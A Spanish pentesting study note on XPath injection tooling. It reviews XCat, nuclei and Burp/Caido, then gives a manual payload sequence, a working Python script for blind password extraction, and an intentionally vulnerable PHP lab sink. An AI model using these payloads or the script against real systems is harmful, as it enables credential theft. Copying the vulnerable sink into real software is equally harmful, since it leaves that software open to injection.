---
tags:
  - Web/Red-Team
  - XPath
  - Pentesting/Enumeracion
  - Pentesting/Explotacion
  - Tipo/Arsenal
Descripción: "XCat, su modo out-of-band y el estado real de mantenimiento del tooling, más el procedimiento manual que lo sustituye cuando falla"
Fecha de actualización: 2026-12-27
Nota previa: "[[06 - Evasión de filtros y WAF en XPath]]"
Nota siguiente: "[[08 - Prevención de XPath Injection]]"
Area: "[[XPath Injection.base|XPath Injection]]"
---

La explotación manual de XPath —oráculo, `schema walking`, extracción carácter a carácter— es inviable a mano contra un objetivo real. El tooling automatiza la detección y la extracción, pero conviene empezar por el dato incómodo: <mark style="background: #FF5582A6;">el arsenal de XPath es el más abandonado de todas las familias de inyección</mark>, y saberlo cambia cómo lo usas.

# Estado real del mantenimiento (verificado 2026-12-27)

| Herramienta | Último commit | Última release | Estado |
| - | - | - | - |
| [`XCat`](https://github.com/orf/xcat) | **2023-01-11** | **v1.2.0 · 2021-03-31** | <mark style="background: #FFB8EBA6;">Dormida ~4 años</mark>, no archivada |
| [`xxxpwn`](https://github.com/feakk/xxxpwn) | 2026-01-29 | — | <mark style="background: #FF5582A6;">**Archivada** (solo lectura)</mark> |
| `nuclei` (plantilla `xpath-error-based`) | activo | — | ✅ Mantenido |
| Burp Suite Pro / Caido | activo | — | ✅ Mantenido |

<mark style="background: #8000E1A6;">No hay reemplazo moderno</mark>. La consecuencia práctica no es "no uses XCat" —sigue funcionando y su diseño es bueno— sino: **no esperes que entienda un objetivo de 2026**, asume que vas a terminar a mano, y ten el procedimiento manual (§4) preparado de antemano.

# 1 · XCat — el estándar para XPath ciega

<mark style="background: #ADCCFFA6;">[`XCat`](https://github.com/orf/xcat) es una CLI en Python (de Tom Forbes) que automatiza la detección y explotación de blind XPath injection</mark>. Tiene set propio en el arsenal del vault: [[00 - Introducción a XCat|estado real y qué significan sus features]] y [[01 - Explotación con XCat y el relevo manual|flags, modo OOB y el script que lo sustituye]].

En PyPI la versión publicada es la **1.1.0** (requiere Python ≥3.7), por detrás del tag `v1.2.0` del repositorio:

```shell-session
$ pipx install xcat          # aislado: evita romper el entorno del sistema
$ xcat --version
```

> [!warning]+ Instalarlo en 2026
> Las instrucciones clásicas (`pip3 install cython && pip3 install xcat`) chocan con los Python modernos: entornos gestionados externamente (PEP 668), dependencias ancladas a versiones viejas y compilación de Cython. <mark style="background: #FFB86CA6;">Usa `pipx`, o mejor, un contenedor con Python 3.9-3.11</mark>:
> ```shell-session
> $ docker run --rm -it --network host python:3.11-slim \
>     bash -c "pip install -q xcat && xcat --help"
> ```
> Si pierdes más de diez minutos peleando con el entorno, pasa al procedimiento manual: no merece la pena.

## Los comandos y lo que hace cada uno

| Comando | Qué hace |
| - | - |
| `detect` | Detecta la inyección, el contexto y **perfila las capacidades del motor** |
| `run` | Vuelca el documento XML completo |
| `shell` | Consola interactiva para lanzar expresiones XPath contra el objetivo |
| `injections` | Lista los tipos de inyección que conoce |
| `ip` | Muestra la IP que el objetivo ve (para el modo OOB) |

Se le pasa la URL, el parámetro **vulnerable**, la lista de parámetros a enviar, y un `--true-string` que indica cuándo la consulta devolvió datos (un `!` delante lo niega):

```shell-session
$ xcat detect http://172.17.0.2/index.php q q=BAR f=fullstreetname --true-string='!No Result'

function call - last string parameter - single quote
Detected features:
  substring-search: True
  doc-function: False
  oob-http: False
  xpath-2: False
  ...
```

> [!important]+ Esa salida es la nota 00 en forma de herramienta — léela
> `doc-function: False`, `oob-http: False`, `xpath-2: False` no es un fallo de XCat: es <mark style="background: #8000E1A6;">el diagnóstico correcto de que el objetivo es un motor XPath 1.0</mark> (PHP, lxml, Java o .NET), donde las funciones out-of-band no existen. Mucha gente ve esos `False` y sigue probando `payloads` con `doc()`. La línea `function call - last string parameter - single quote` es igual de valiosa: te da el **contexto de inyección** exacto sin que hayas tenido que tantearlo.

Para inyección en POST se añaden `-m POST` y `--encode FORM`:

```shell-session
$ xcat run http://172.17.0.2/index.php username username=admin -m POST \
    --true-string=successfully --encode FORM
<users><user><username>kgrenvile</username><password>cf9f2931ea9c3deb33e4405b420c4c99</password>...</users>
```

> [!success]+ Aceleración out-of-band: de un bit por petición a todo de golpe
> Si el motor soporta `doc()` —es decir, Saxon—, <mark style="background: #FFB86CA6;">XCat exfiltra *out-of-band*</mark>: en lugar de un bit por petición, embebe los datos en una URL que el servidor solicita a un servidor HTTP que XCat levanta, convirtiendo la extracción ciega en algo casi tan rápido como una in-band ([writeup del autor](https://tomforb.es/blog/exploiting-xpath-injection-vulnerabilities-with-xcat-1/)). Degrada con elegancia a técnicas más lentas si no está disponible — que, dado el panorama de motores, es casi siempre.

## Flags que importan

| Flag | Para qué |
| - | - |
| `--true-string` / `--false-string` | Define el oráculo. **Lo más importante**: con un `!` delante se niega |
| `-m POST` | Método |
| `--encode FORM\|JSON\|URL` | Cómo codificar el cuerpo. `JSON` para APIs |
| `-c`, `--cookie` | Sesión autenticada |
| `-H` | Cabeceras extra |
| `--concurrency` | <mark style="background: #FF5582A6;">Bájalo a 1-2 contra objetivos con rate limit</mark>; por defecto satura |
| `-x`, `--proxy` | Pasar por Burp para ver lo que hace y aprender el `payload` |

<mark style="background: #8000E1A6;">El `--proxy` apuntando a Burp es el mejor uso pedagógico de la herramienta</mark>: ves exactamente qué expresiones XPath genera, y de ahí sacas el `payload` manual que necesitarás cuando la herramienta no encaje.

# 2 · nuclei — detección a escala

La plantilla `dast/vulnerabilities/injection/xpath-error-based.yaml` inyecta simplemente `'` y `"` como *postfix* en cada parámetro y busca las siete firmas de error de motor que recoge la [[01 - Detección de XPath Injection|nota 01]]:

```shell-session
$ nuclei -u https://target.htb -dast -tags xpath
```

<mark style="background: #FFB8EBA6;">Detecta, no explota</mark>, y solo el caso *error-based*: una XPath ciega se le escapa por completo. Para bug bounty a escala es lo correcto (barato, bajo ruido); para un pentest dirigido, es el punto de partida.

# 3 · Burp Suite / Caido

Para el trabajo fino: **Repeater** para confirmar el contexto y ajustar el `payload`, e **Intruder** para iterar carácter a carácter o pilotar la búsqueda binaria de la [[05 - XPath ciega y basada en tiempo|extracción ciega]].

La configuración que rinde:

- **Grep - Match** con la regex compuesta de los siete motores (nota 01) → identificación automática en la tabla de resultados.
- **Grep - Extract** sobre el fragmento que refleje el dato → convierte Intruder en extractor, sin escribir código ([[08 - Fuzzing web - Burp Intruder y ZAP Fuzzer|Intruder]]).
- **Cluster bomb** con posición × charset para la extracción ciega.
- El scanner activo de Burp Pro incluye *checks* de XPath injection; en Caido, el flujo equivalente es *Automate* con la misma lista de `payloads`.

# 4 · El procedimiento manual, que es el que acabas usando

Dado el estado del tooling, conviene tenerlo escrito. Orden de peticiones, de más informativo a menos:

```text
1.  '                                   → ¿error? → el mensaje NOMBRA el motor
2.  ''                                  → ¿vuelve a la normalidad? → inyección confirmada
3.  ' or count(/*)>0 or '               → ¿cambia? → controlas la lógica
4.  ' or name(/*[1])='x' or '           → iterar: nombre del nodo raíz
5.  ' or count(/*[1]/*)>N or '          → cuántos hijos tiene la raíz
6.  f = campo | //text()                → si hay parámetro de salida: volcado directo
7.  substring(...) + substring-before() → extracción ciega con búsqueda binaria
```

Y el script mínimo, con el primitivo de comparación correcto para XPath 1.0:

```python
import requests, math
URL, TRUE_MARK = "https://target.htb/search", "Message sent"
CS = "_abcdefghijklmnopqrstuvwxyz0123456789"      # el '_' es centinela

def ask(expr):
    r = requests.get(URL, params={"user": f"invalid' or {expr} and '1'='1"})
    return TRUE_MARK in r.text

assert ask("'1'='1"), "oraculo roto: control positivo falla"
assert not ask("'1'='2"), "oraculo roto: control negativo pasa"

def char_at(path, i):
    """Busqueda binaria sobre el indice del caracter dentro de CS."""
    lo, hi = 1, len(CS) - 1
    idx = f"string-length(substring-before('{CS}',substring({path},{i},1)))"
    while lo < hi:
        mid = (lo + hi) // 2
        if ask(f"{idx}>{mid}"): lo = mid + 1
        else:                   hi = mid
    return CS[lo]

n = next(k for k in range(1, 64) if not ask(f"string-length(//user[1]/password)>{k}"))
print("".join(char_at("//user[1]/password", i) for i in range(1, n + 1)))
```

> [!important]+ La herramienta acelera, no sustituye
> XCat depende por completo de su *feature-detection*: ante un contexto no estándar (encoding a medida, un oráculo que no sea contenido ni tiempo, un filtro personalizado, una API JSON anidada) falla o da falsos negativos — y lleva cuatro años sin recibir un parche para nada de eso. <mark style="background: #8000E1A6;">Saber construir el oráculo, el `substring-before` y recorrer el esquema a mano</mark> —las notas [[04 - Exfiltración avanzada (schema walking)|04]] y [[05 - XPath ciega y basada en tiempo|05]]— es lo que permite explotar cuando la automatización se atasca. Misma regla que con [[13 - Herramientas para Blind SQLi|SQLMap en blind SQLi]], solo que aquí el margen es mucho mayor.

# 5 · Librerías de payloads y laboratorio

[PayloadsAllTheThings — XPATH Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/XPATH%20Injection/) y [HackTricks](https://book.hacktricks.wiki/en/pentesting-web/xpath-injection.html) mantienen catálogos para prueba manual y para alimentar Intruder. Para desarrollar `payloads` sin tocar el objetivo, un laboratorio local de tres líneas:

```php
<?php   // lab.php — reproduce el sink vulnerable
$doc = new DOMDocument(); $doc->load('users.xml');
$xp  = new DOMXPath($doc);
var_dump($xp->query("/users/user[username/text()='" . $_GET['u'] . "']")->length);
```

<mark style="background: #FFB86CA6;">Con eso compruebas si un `payload` es sintácticamente válido antes de gastarlo contra producción</mark>, y de paso ves el mensaje de error exacto que produce cada variante — que es la mitad de la detección.

Cerrado el lado ofensivo, el defensivo: [[08 - Prevención de XPath Injection]].

> [!info]+ Fuentes
> Estado de los repositorios verificado contra la [API de GitHub](https://api.github.com/repos/orf/xcat) el 2026-12-27 · versión publicada contra la [API de PyPI](https://pypi.org/pypi/xcat/json) · [XCat — documentación](https://xcat.readthedocs.io/) y [writeup del autor](https://tomforb.es/blog/exploiting-xpath-injection-vulnerabilities-with-xcat-1/) · plantilla [`xpath-error-based.yaml`](https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/injection/xpath-error-based.yaml) · [PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/XPATH%20Injection/).
